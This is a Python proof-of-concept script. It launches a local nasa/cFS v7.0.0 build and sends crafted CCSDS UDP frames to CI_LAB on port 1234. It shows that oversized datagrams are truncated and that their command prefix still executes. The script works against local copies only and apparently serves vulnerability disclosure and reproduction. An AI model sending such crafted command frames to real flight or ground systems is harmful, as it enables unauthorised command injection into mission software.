#!/usr/bin/env python3
"""Black-box PoC for CI_LAB oversized UDP datagram truncation on nasa/cFS v7.0.0."""

from __future__ import annotations

import argparse
import hashlib
import json
import pathlib
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time

UDP_PORT = 1234
READY_MARKER = "CFE_ES_Main entering OPERATIONAL state"
CI_READY_MARKER = "CI_LAB listening on UDP port: 1234"
NOOP_EVENT_RE = re.compile(r"/CI_LAB 5:\s+CI: NOOP command\. Version 7\.0\.0\.0")
TRUNCATION_EVENT_RE = re.compile(
    r"/CI_LAB 8:\s+CI: cmd dropped - length mismatch, 769 \(hdr\) / 768 \(packet\)"
)


def sha256(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def build_frame(mid: int, function_code: int, payload: bytes = b"", seq: int = 0) -> bytes:
    """Build the default cFS 8-byte CCSDS command header plus payload."""
    total = 8 + len(payload)
    header = (
        mid.to_bytes(2, "big")
        + (0xC000 | (seq & 0x3FFF)).to_bytes(2, "big")
        + (total - 7).to_bytes(2, "big")
        + bytes([function_code & 0xFF, 0])
    )
    frame = header + payload
    assert len(frame) == total
    return frame


def build_frames() -> dict[str, bytes]:
    normal_noop = build_frame(0x1884, 0, seq=1)
    oversized_declared_8 = build_frame(0x1884, 0, seq=2) + bytes(761)
    oversized_declared_769 = (
        (0x1884).to_bytes(2, "big")
        + (0xC003).to_bytes(2, "big")
        + (769 - 7).to_bytes(2, "big")
        + bytes([0, 0])
        + bytes(761)
    )
    assert len(normal_noop) == 8
    assert len(oversized_declared_8) == 769
    assert len(oversized_declared_769) == 769
    return {
        "normal_noop": normal_noop,
        "oversized_noop_prefix": oversized_declared_8,
        "oversized_declared_769": oversized_declared_769,
    }


class CfsRunner:
    def __init__(self, cfs_build_dir: pathlib.Path) -> None:
        exe = cfs_build_dir / "exe" / "cpu1"
        if not (exe / "core-cpu1").is_file():
            raise RuntimeError(f"core-cpu1 not found under {cfs_build_dir}")
        self._tmp = tempfile.TemporaryDirectory(prefix="chaosark-cfs7-ci-lab-")
        self.work = pathlib.Path(self._tmp.name)
        shutil.copytree(exe, self.work, dirs_exist_ok=True, symlinks=True)
        self.lines: list[str] = []
        self._lock = threading.Lock()
        self.proc = subprocess.Popen(
            [str(self.work / "core-cpu1")],
            cwd=self.work,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )
        self._reader = threading.Thread(target=self._read_output, daemon=True)
        self._reader.start()
        self._wait_ready()

    def _read_output(self) -> None:
        assert self.proc.stdout is not None
        for line in self.proc.stdout:
            with self._lock:
                self.lines.append(line.rstrip("\n"))

    def output(self) -> str:
        with self._lock:
            return "\n".join(self.lines) + ("\n" if self.lines else "")

    def _wait_ready(self, timeout: float = 25.0) -> None:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            out = self.output()
            if "CI: bind socket failed" in out or "CI: create socket failed" in out:
                raise RuntimeError("CI_LAB failed to bind UDP port 1234")
            if READY_MARKER in out and CI_READY_MARKER in out:
                return
            if self.proc.poll() is not None:
                raise RuntimeError(f"core-cpu1 exited before ready ({self.proc.returncode})")
            time.sleep(0.1)
        raise RuntimeError("timed out waiting for upstream cFS CI_LAB readiness")

    def wait_until(self, predicate, timeout: float, description: str) -> None:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            if predicate(self.output()):
                return
            if self.proc.poll() is not None:
                break
            time.sleep(0.1)
        raise RuntimeError(f"timed out waiting for {description}")

    def close(self) -> str:
        if self.proc.poll() is None:
            self.proc.terminate()
            try:
                self.proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self.proc.kill()
                self.proc.wait(timeout=5)
        self._reader.join(timeout=2)
        out = self.output()
        self._tmp.cleanup()
        return out


def send_udp(payload: bytes) -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        return sock.sendto(payload, ("127.0.0.1", UDP_PORT))


def relevant_lines(output: str) -> list[str]:
    return [
        line
        for line in output.splitlines()
        if "/CI_LAB 5:" in line
        or "/CI_LAB 8:" in line
        or "/CI_LAB 10:" in line
        or "CFE_ES_Main entering OPERATIONAL state" in line
    ]


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "--cfs-build-dir",
        default="/opt/cfs/build-native",
        type=pathlib.Path,
        help="upstream nasa/cFS build-native directory",
    )
    parser.add_argument("--output-dir", type=pathlib.Path, help="directory for result.json and captured_output.txt")
    parser.add_argument("--quiet-output", action="store_true", help="do not print the full cFS console output")
    args = parser.parse_args()

    frames = build_frames()
    error: str | None = None
    output = ""
    runner: CfsRunner | None = None
    try:
        runner = CfsRunner(args.cfs_build_dir)

        send_udp(frames["normal_noop"])
        runner.wait_until(
            lambda out: len(NOOP_EVENT_RE.findall(out)) >= 1,
            timeout=5.0,
            description="the normal 8-byte NOOP event",
        )

        send_udp(frames["oversized_noop_prefix"])
        runner.wait_until(
            lambda out: len(NOOP_EVENT_RE.findall(out)) >= 2,
            timeout=5.0,
            description="the 769-byte datagram's retained NOOP prefix to execute",
        )

        send_udp(frames["oversized_declared_769"])
        runner.wait_until(
            lambda out: TRUNCATION_EVENT_RE.search(out) is not None,
            timeout=5.0,
            description="CI_LAB to report 769-byte header versus 768-byte received packet",
        )
        time.sleep(0.2)
    except Exception as exc:  # noqa: BLE001 - evidence is returned for any failure
        error = str(exc)
    finally:
        if runner is not None:
            output = runner.close()

    noop_count = len(NOOP_EVENT_RE.findall(output))
    truncation_count = len(TRUNCATION_EVENT_RE.findall(output))
    checks = {
        "normal_and_retained_prefix_noop_events": noop_count == 2,
        "truncation_event_observed": truncation_count == 1,
        "core_reported_operational": READY_MARKER in output,
    }
    predicate = error is None and all(checks.values())
    result = {
        "predicate": predicate,
        "error": error,
        "checks": checks,
        "frames": {
            name: {
                "udp_length": len(data),
                "ccsds_declared_length": int.from_bytes(data[4:6], "big") + 7,
                "sha256": sha256(data),
                "prefix_hex": data[:8].hex(),
            }
            for name, data in frames.items()
        },
        "evidence": {
            "noop_event_count": noop_count,
            "truncation_event_count": truncation_count,
            "matched_lines": relevant_lines(output),
        },
        "reproduction": {
            "target": "upstream nasa/cFS v7.0.0, native pc-linux build",
            "udp_endpoint": f"127.0.0.1:{UDP_PORT}",
            "poc_sha256": sha256(pathlib.Path(__file__).read_bytes()),
        },
    }

    if args.output_dir:
        args.output_dir.mkdir(parents=True, exist_ok=True)
        (args.output_dir / "captured_output.txt").write_text(output)
        (args.output_dir / "result.json").write_text(json.dumps(result, indent=2, sort_keys=True) + "\n")

    if not args.quiet_output:
        print("===== RAW core-cpu1 OUTPUT =====")
        print(output)
    print("===== RESULT =====")
    print(json.dumps(result, indent=2, sort_keys=True))
    return 0 if predicate else 1


if __name__ == "__main__":
    raise SystemExit(main())
